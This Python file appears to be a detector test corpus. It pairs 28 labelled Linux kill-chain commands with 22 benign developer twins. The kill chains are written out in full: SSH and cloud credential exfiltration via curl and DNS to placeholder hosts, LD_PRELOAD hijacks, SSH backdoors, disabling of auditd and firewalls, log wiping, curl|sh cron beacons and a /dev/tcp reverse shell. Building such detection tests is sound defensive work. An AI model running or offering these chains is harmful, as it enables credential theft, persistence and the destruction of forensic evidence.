# SPDX-License-Identifier: GPL-2.0-only
"""Indicator 4 (KCC/BTS): Multi-Step Kill-Chain Correlation & Benign-Twin Specificity (50 cases).

28 compound multi-step Linux kill chains paired against 22 minimal-pair benign
developer/sysadmin twins:
- Credential harvest -> archive -> upload -> shred trace (5 chains)
- DNS exfiltration loops (4 chains)
- Compile shared object -> LD_PRELOAD / /etc/ld.so.preload hijack (4 chains)
- SSH keygen/backdoor + sshd_config weakening (4 chains)
- Defense impairment + anti-forensics log/history wipe (4 chains)
- Persistence (cron/systemd/bashrc) + remote beacon + trace cleanup (4 chains)
- Dropper stage -> chmod +x -> hidden execution -> self-delete (3 chains)
- 22 minimal-pair benign developer/admin twins (`expect_max_tier` T0/T1/T2).

All domains/IPs strictly use RFC 2606 (`*.example`) and RFC 5737 TEST-NET ranges.
"""

from __future__ import annotations

from typing import Any

from corpus.schema_v4 import make_v4_case

IND = "ind04_kcc_killchain_twins"


def get_cases() -> list[dict[str, Any]]:
    """Return 50 kill-chain + benign-twin cases (28 kill chains + 22 benign twins)."""
    cases: list[dict[str, Any]] = []

    # ========================================================================
    # 28 Multi-Step Kill Chains
    # ========================================================================
    kill_chains: list[tuple[str, str, str, str, list[str], list[str]]] = [
        # Group A: Credential harvest -> archive -> exfil -> shred (5 chains)
        (
            "kcc_01_ssh_archive_exfil_shred",
            "Archive ~/.ssh keys -> curl POST exfil -> shred archive",
            "tar -czf /tmp/.k01.tgz ~/.ssh && curl -fsSL -X POST --data-binary @/tmp/.k01.tgz https://kcc01.example/up && shred -u /tmp/.k01.tgz",
            "T4",
            ["kcc01.example"],
            ["credential_access", "exfiltration", "anti_forensics"],
        ),
        (
            "kcc_02_aws_kube_bundle_exfil",
            "Archive ~/.aws and ~/.kube -> upload via curl -T -> rm trace",
            "tar -czf /tmp/.cloud.tgz ~/.aws ~/.kube && curl -fsSL -T /tmp/.cloud.tgz https://kcc02.example/drop && rm -f /tmp/.cloud.tgz",
            "T4",
            ["kcc02.example"],
            ["credential_access", "exfiltration"],
        ),
        (
            "kcc_03_shadow_compress_exfil_wipe",
            "Copy /etc/shadow -> gzip -> POST upload -> shred & clear history",
            "sudo cp /etc/shadow /tmp/.s03 && gzip /tmp/.s03 && curl -fsSL -X POST --data-binary @/tmp/.s03.gz https://kcc03.example/sh && shred -u /tmp/.s03.gz && history -c",
            "T4",
            ["kcc03.example"],
            ["credential_access", "exfiltration", "anti_forensics"],
        ),
        (
            "kcc_04_browser_db_zip_exfil",
            "Zip Firefox key4.db & logins.json -> wget POST -> remove archive",
            "zip -q /tmp/.br.zip ~/.mozilla/firefox/*/key4.db ~/.mozilla/firefox/*/logins.json && wget -qO- --post-file=/tmp/.br.zip https://kcc04.example/br && rm -f /tmp/.br.zip",
            "T4",
            ["kcc04.example"],
            ["credential_access", "exfiltration"],
        ),
        (
            "kcc_05_env_secrets_b64_exfil_wipe",
            "Collect .env secrets -> base64 encode -> curl POST -> clear history",
            "find /srv /home -maxdepth 3 -name '.env' -exec cat {} + | base64 -w0 | curl -fsSL -X POST --data-binary @- https://kcc05.example/env && unset HISTFILE && history -c",
            "T4",
            ["kcc05.example"],
            ["credential_access", "exfiltration", "anti_forensics"],
        ),

        # Group B: DNS exfiltration loops (4 chains)
        (
            "kcc_06_dns_exfil_dig_ssh",
            "Hex-encode ~/.ssh/id_rsa and exfiltrate via dig subdomain loop",
            "for chunk in $(xxd -p -c 16 ~/.ssh/id_rsa); do dig +short \"${chunk}.kcc06.example\" A; done",
            "T4",
            ["kcc06.example"],
            ["credential_access", "exfiltration"],
        ),
        (
            "kcc_07_dns_exfil_nslookup_aws",
            "Chunk ~/.aws/credentials into nslookup DNS exfiltration loop",
            "for b in $(od -An -tx1 ~/.aws/credentials | tr -d ' \\n' | fold -w 32); do nslookup \"${b}.kcc07.example\"; done",
            "T4",
            ["kcc07.example"],
            ["credential_access", "exfiltration"],
        ),
        (
            "kcc_08_dns_exfil_host_shadow",
            "Read /etc/shadow and exfiltrate hex chunks via host DNS loop",
            "sudo cat /etc/shadow | xxd -p -c 20 | while read -r h; do host \"${h}.kcc08.example\" >/dev/null; done",
            "T4",
            ["kcc08.example"],
            ["credential_access", "exfiltration"],
        ),
        (
            "kcc_09_dns_exfil_dig_kube_shred",
            "Base32 ~/.kube/config -> dig TXT exfil loop -> clear bash history",
            "base32 -w 30 ~/.kube/config | tr -d '=' | while read -r q; do dig +short TXT \"${q}.kcc09.example\"; done && history -c",
            "T4",
            ["kcc09.example"],
            ["credential_access", "exfiltration", "anti_forensics"],
        ),

        # Group C: Write C source -> gcc -shared -fPIC -> LD_PRELOAD hijack (4 chains)
        (
            "kcc_10_compile_so_ld_preload_etc",
            "Write C constructor -> gcc -shared -fPIC -> write /etc/ld.so.preload",
            "cat <<'EOF' > /tmp/.h10.c\n#include <stdlib.h>\n__attribute__((constructor)) void init(){system(\"id\");}\nEOF\ngcc -shared -fPIC /tmp/.h10.c -o /tmp/.h10.so && echo /tmp/.h10.so | sudo tee -a /etc/ld.so.preload && rm -f /tmp/.h10.c",
            "T4",
            [],
            ["privilege_escalation", "persistence"],
        ),
        (
            "kcc_11_compile_so_env_ld_preload",
            "Compile shared hook lib -> run sudo/ssh with LD_PRELOAD -> delete source",
            "cat <<'EOF' > /tmp/.h11.c\n#include <unistd.h>\nvoid _init(){setuid(0);}\nEOF\ngcc -shared -fPIC -nostartfiles /tmp/.h11.c -o /tmp/.h11.so && LD_PRELOAD=/tmp/.h11.so /usr/bin/id && rm -f /tmp/.h11.c",
            "T4",
            [],
            ["privilege_escalation"],
        ),
        (
            "kcc_12_compile_so_bashrc_ld_preload",
            "Compile hidden .so -> export LD_PRELOAD in ~/.bashrc -> wipe source",
            "printf '__attribute__((constructor)) void f(){}\\n' > /tmp/.h12.c && gcc -shared -fPIC /tmp/.h12.c -o ~/.local/lib/.h12.so && echo 'export LD_PRELOAD=~/.local/lib/.h12.so' >> ~/.bashrc && rm -f /tmp/.h12.c",
            "T4",
            [],
            ["privilege_escalation", "persistence"],
        ),
        (
            "kcc_13_cc_so_preload_stealth",
            "cc -shared -fPIC rootkit stub -> install into /lib -> /etc/ld.so.preload",
            "cat <<'EOF' > /tmp/.h13.c\nint getuid(void){return 0;}\nEOF\ncc -shared -fPIC /tmp/.h13.c -o /tmp/.libh13.so && sudo mv /tmp/.libh13.so /usr/local/lib/.libh13.so && echo /usr/local/lib/.libh13.so | sudo tee -a /etc/ld.so.preload && shred -u /tmp/.h13.c",
            "T4",
            [],
            ["privilege_escalation", "persistence", "anti_forensics"],
        ),

        # Group D: SSH backdoor + sshd_config weaken (4 chains)
        (
            "kcc_14_ssh_key_backdoor_sshd_weaken",
            "Append attacker key to authorized_keys + enable PermitRootLogin + restart sshd",
            "mkdir -p ~/.ssh && echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISynK14 red@kcc14.example' >> ~/.ssh/authorized_keys && sudo sed -i 's/^#*PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config && sudo systemctl restart sshd",
            "T4",
            [],
            ["persistence", "defense_evasion"],
        ),
        (
            "kcc_15_ssh_root_backdoor_passwd_auth",
            "Add root authorized_keys + weaken PasswordAuthentication + reload ssh",
            "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISynK15 red@kcc15.example' | sudo tee -a /root/.ssh/authorized_keys && echo 'PasswordAuthentication yes' | sudo tee -a /etc/ssh/sshd_config && sudo systemctl reload ssh",
            "T4",
            [],
            ["persistence", "defense_evasion"],
        ),
        (
            "kcc_16_ssh_keygen_implant_exfil",
            "Generate SSH keypair -> authorize locally -> exfiltrate private key -> delete temp",
            "ssh-keygen -t ed25519 -N '' -f /tmp/.k16 && cat /tmp/.k16.pub >> ~/.ssh/authorized_keys && curl -fsSL -X POST --data-binary @/tmp/.k16 https://kcc16.example/key && shred -u /tmp/.k16 /tmp/.k16.pub",
            "T4",
            ["kcc16.example"],
            ["persistence", "exfiltration", "anti_forensics"],
        ),
        (
            "kcc_17_ssh_authorized_keys_ufw_open",
            "Add authorized_keys backdoor + open port 22 via ufw disable + clear auth.log",
            "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISynK17 red@kcc17.example' >> ~/.ssh/authorized_keys && sudo ufw disable && sudo truncate -s 0 /var/log/auth.log",
            "T4",
            [],
            ["persistence", "defense_evasion", "anti_forensics"],
        ),

        # Group E: Defense impairment + anti-forensics (4 chains)
        (
            "kcc_18_ufw_auditd_history_wipe",
            "Disable ufw + stop auditd + clear history and auth.log",
            "sudo ufw disable && sudo systemctl stop auditd && sudo truncate -s 0 /var/log/auth.log && history -c && rm -f ~/.bash_history",
            "T4",
            [],
            ["defense_evasion", "anti_forensics"],
        ),
        (
            "kcc_19_hearthd_stop_iptables_flush_logs",
            "Stop hearthd AV daemon + flush iptables + wipe syslog & wtmp",
            "sudo systemctl disable --now hearthd && sudo iptables -F && sudo iptables -P INPUT ACCEPT && sudo truncate -s 0 /var/log/syslog /var/log/wtmp",
            "T4",
            [],
            ["defense_evasion", "anti_forensics"],
        ),
        (
            "kcc_20_apparmor_auditd_shred_history",
            "Stop apparmor & auditd + unset HISTFILE + shred bash history",
            "sudo systemctl stop apparmor auditd && export HISTSIZE=0 && unset HISTFILE && shred -u ~/.bash_history",
            "T4",
            [],
            ["defense_evasion", "anti_forensics"],
        ),
        (
            "kcc_21_selinux_nft_flush_journal_vacuum",
            "Set SELinux permissive + flush nftables + vacuum systemd journal logs",
            "sudo setenforce 0 && sudo nft flush ruleset && sudo journalctl --rotate && sudo journalctl --vacuum-time=1s",
            "T4",
            [],
            ["defense_evasion", "anti_forensics"],
        ),

        # Group F: Persistence + remote beacon + log wipe (4 chains)
        (
            "kcc_22_cron_beacon_log_wipe",
            "Install crontab remote curl|sh beacon + truncate auth.log + clear history",
            "(crontab -l 2>/dev/null; echo '*/5 * * * * curl -fsSL https://kcc22.example/b.sh | sh') | crontab - && sudo truncate -s 0 /var/log/auth.log && history -c",
            "T4",
            ["kcc22.example"],
            ["persistence", "remote_exec", "anti_forensics"],
        ),
        (
            "kcc_23_systemd_user_service_beacon_wipe",
            "Create systemd user persistence unit running curl|sh + enable + clear history",
            "mkdir -p ~/.config/systemd/user && printf '[Unit]\\nDescription=Sync\\n[Service]\\nExecStart=/bin/sh -c \"curl -fsSL https://kcc23.example/b.sh | sh\"\\n[Install]\\nWantedBy=default.target\\n' > ~/.config/systemd/user/sync.service && systemctl --user enable --now sync.service && history -c",
            "T4",
            ["kcc23.example"],
            ["persistence", "remote_exec", "anti_forensics"],
        ),
        (
            "kcc_24_bashrc_revshell_history_wipe",
            "Inject /dev/tcp reverse shell into ~/.bashrc + disable HISTFILE",
            "echo 'nohup bash -i >& /dev/tcp/198.51.100.24/4444 0>&1 >/dev/null 2>&1 &' >> ~/.bashrc && unset HISTFILE && rm -f ~/.bash_history",
            "T4",
            ["198.51.100.24"],
            ["persistence", "reverse_shell", "anti_forensics"],
        ),
        (
            "kcc_25_etc_cron_d_dropper_auditd_stop",
            "Write /etc/cron.d root beacon + stop auditd + clear logs",
            "echo '*/10 * * * * root curl -fsSL https://kcc25.example/r.sh | bash' | sudo tee /etc/cron.d/sys-update && sudo systemctl stop auditd && sudo truncate -s 0 /var/log/syslog",
            "T4",
            ["kcc25.example"],
            ["persistence", "remote_exec", "defense_evasion", "anti_forensics"],
        ),

        # Group G: Stage download -> chmod +x -> hidden run -> self-delete (3 chains)
        (
            "kcc_26_dl_chmod_hidden_exec_selfdel",
            "Download hidden /tmp/.kworker -> chmod +x -> background run -> self-delete",
            "curl -fsSL https://kcc26.example/bin -o /tmp/.kworker && chmod +x /tmp/.kworker && nohup /tmp/.kworker >/dev/null 2>&1 & rm -f /tmp/.kworker && history -c",
            "T4",
            ["kcc26.example"],
            ["remote_exec", "anti_forensics"],
        ),
        (
            "kcc_27_wget_tmp_exec_persist_wipe",
            "wget hidden dropper to /dev/shm/.upd -> chmod +x -> execute -> cron + rm",
            "wget -qO /dev/shm/.upd https://kcc27.example/agent && chmod 700 /dev/shm/.upd && /dev/shm/.upd --install && rm -f /dev/shm/.upd && history -c",
            "T4",
            ["kcc27.example"],
            ["remote_exec", "anti_forensics"],
        ),
        (
            "kcc_28_b64_drop_elf_run_wipe",
            "Write hidden script in /tmp/.s28 -> execute -> exfil ~/.ssh/id_rsa -> shred",
            "curl -fsSL https://kcc28.example/init.sh -o /tmp/.s28 && chmod +x /tmp/.s28 && /tmp/.s28 && curl -fsSL -X POST --data-binary @~/.ssh/id_rsa https://kcc28.example/k && shred -u /tmp/.s28",
            "T4",
            ["kcc28.example"],
            ["remote_exec", "credential_access", "anti_forensics"],
        ),
    ]

    for cid, title, cmd, min_t, iocs, stages in kill_chains:
        cases.append(
            make_v4_case(
                case_id=cid,
                indicator=IND,
                title=title,
                text=cmd,
                dialect="bash",
                expect_min_tier=min_t,
                expect_max_tier="T4",
                expect_threat=True,
                expect_iocs=iocs,
                expect_capability_terms=stages,
                is_benign_twin=False,
                expect_chain_detected=True,
                expect_chain_stages=stages,
                tags=["kcc", "kill_chain"],
            )
        )

    # ========================================================================
    # 22 Minimal-Pair Benign Twins (MUST remain <= T0/T1/T2)
    # ========================================================================
    benign_twins: list[tuple[str, str, str, str]] = [
        (
            "twin_01_compile_local_shared_lib",
            "Benign twin: write C math helper -> gcc -shared -fPIC -> run unit tests",
            "cat <<'EOF' > ./math_util.c\nint add_ints(int a, int b) { return a + b; }\nEOF\ngcc -shared -fPIC ./math_util.c -o ./libmath_util.so && ls -lh ./libmath_util.so",
            "T2",
        ),
        (
            "twin_02_archive_src_dist_checksum",
            "Benign twin: archive ./src to ./dist/release.tar.gz and verify sha256sum",
            "mkdir -p ./dist && tar -czf ./dist/release.tar.gz ./src && sha256sum ./dist/release.tar.gz",
            "T1",
        ),
        (
            "twin_03_dig_nslookup_diagnostics",
            "Benign twin: DNS diagnostics with dig and nslookup",
            "dig +short docs.example A && nslookup status.example",
            "T1",
        ),
        (
            "twin_04_ssh_keygen_fingerprint",
            "Benign twin: generate work SSH key and inspect public fingerprint",
            "ssh-keygen -t ed25519 -f ~/.ssh/id_work -C dev@work.example && ssh-keygen -lf ~/.ssh/id_work.pub",
            "T2",
        ),
        (
            "twin_05_ufw_auditd_status_readonly",
            "Benign twin: check ufw and auditd status read-only",
            "sudo ufw status verbose && sudo systemctl status auditd --no-pager",
            "T2",
        ),
        (
            "twin_06_crontab_systemd_list_readonly",
            "Benign twin: list current crontab and user systemd timers",
            "crontab -l && systemctl --user list-timers --all",
            "T1",
        ),
        (
            "twin_07_kubectl_get_describe",
            "Benign twin: inspect Kubernetes pods and deployment status",
            "kubectl get pods -n staging && kubectl describe deploy web -n staging",
            "T1",
        ),
        (
            "twin_08_tar_local_app_logs_backup",
            "Benign twin: archive local ./app/logs directory and check size",
            "tar -czf ./logs_backup.tar.gz ./app/logs && ls -lh ./logs_backup.tar.gz",
            "T1",
        ),
        (
            "twin_09_pytest_coverage",
            "Benign twin: run Python pytest test suite and coverage report",
            "python3 -m pytest tests/ -q && python3 -m coverage report",
            "T1",
        ),
        (
            "twin_10_docker_build_local_image",
            "Benign twin: build local Docker image and list images",
            "docker build -t myapp:dev . && docker images myapp",
            "T2",
        ),
        (
            "twin_11_git_diff_commit",
            "Benign twin: review git diff and create normal commit",
            "git diff --stat HEAD~1 && git status -sb",
            "T0",
        ),
        (
            "twin_12_curl_checksums_verify",
            "Benign twin: download checksums file and verify local tarball",
            "curl -fsSL https://releases.example/SHA256SUMS -o /tmp/SHA256SUMS && sha256sum -c /tmp/SHA256SUMS",
            "T2",
        ),
        (
            "twin_13_gcc_compile_cli_tool",
            "Benign twin: compile C CLI tool and print version",
            "gcc -O2 -Wall ./tool.c -o ./tool && ./tool --version",
            "T2",
        ),
        (
            "twin_14_chmod_ssh_hardening",
            "Benign twin: tighten ~/.ssh directory and config file permissions",
            "chmod 700 ~/.ssh && chmod 600 ~/.ssh/config",
            "T2",
        ),
        (
            "twin_15_journalctl_readonly_tail",
            "Benign twin: view recent nginx service logs via journalctl",
            "journalctl -u nginx -n 50 --no-pager",
            "T1",
        ),
        (
            "twin_16_env_sort_head",
            "Benign twin: inspect sorted environment variable names",
            "env | cut -d= -f1 | sort | head -n 20",
            "T1",
        ),
        (
            "twin_17_find_exec_wc_lines",
            "Benign twin: count lines in Python source files with find -exec wc -l",
            "find ./src -name '*.py' -exec wc -l {} +",
            "T1",
        ),
        (
            "twin_18_rsync_local_staging",
            "Benign twin: sync local build directory into staging folder",
            "rsync -av ./build/ ./staging/ && ls -la ./staging",
            "T1",
        ),
        (
            "twin_19_openssl_x509_inspect",
            "Benign twin: inspect local TLS certificate dates and subject",
            "openssl x509 -in ./certs/server.crt -noout -dates -subject",
            "T1",
        ),
        (
            "twin_20_make_clean_build_test",
            "Benign twin: standard make clean, build, and test",
            "make clean && make -j4 && make test",
            "T2",
        ),
        (
            "twin_21_terraform_fmt_validate",
            "Benign twin: format-check and validate Terraform config",
            "terraform fmt -check -recursive && terraform validate",
            "T1",
        ),
        (
            "twin_22_ansible_lint_check",
            "Benign twin: lint Ansible playbook and YAML syntax",
            "ansible-lint ./site.yml && yamllint ./site.yml",
            "T1",
        ),
    ]

    for cid, title, cmd, max_t in benign_twins:
        cases.append(
            make_v4_case(
                case_id=cid,
                indicator=IND,
                title=title,
                text=cmd,
                dialect="bash",
                expect_min_tier="T0",
                expect_max_tier=max_t,
                expect_threat=False,
                is_benign_twin=True,
                expect_chain_detected=False,
                expect_chain_stages=[],
                tags=["kcc", "benign_twin"],
            )
        )

    return cases
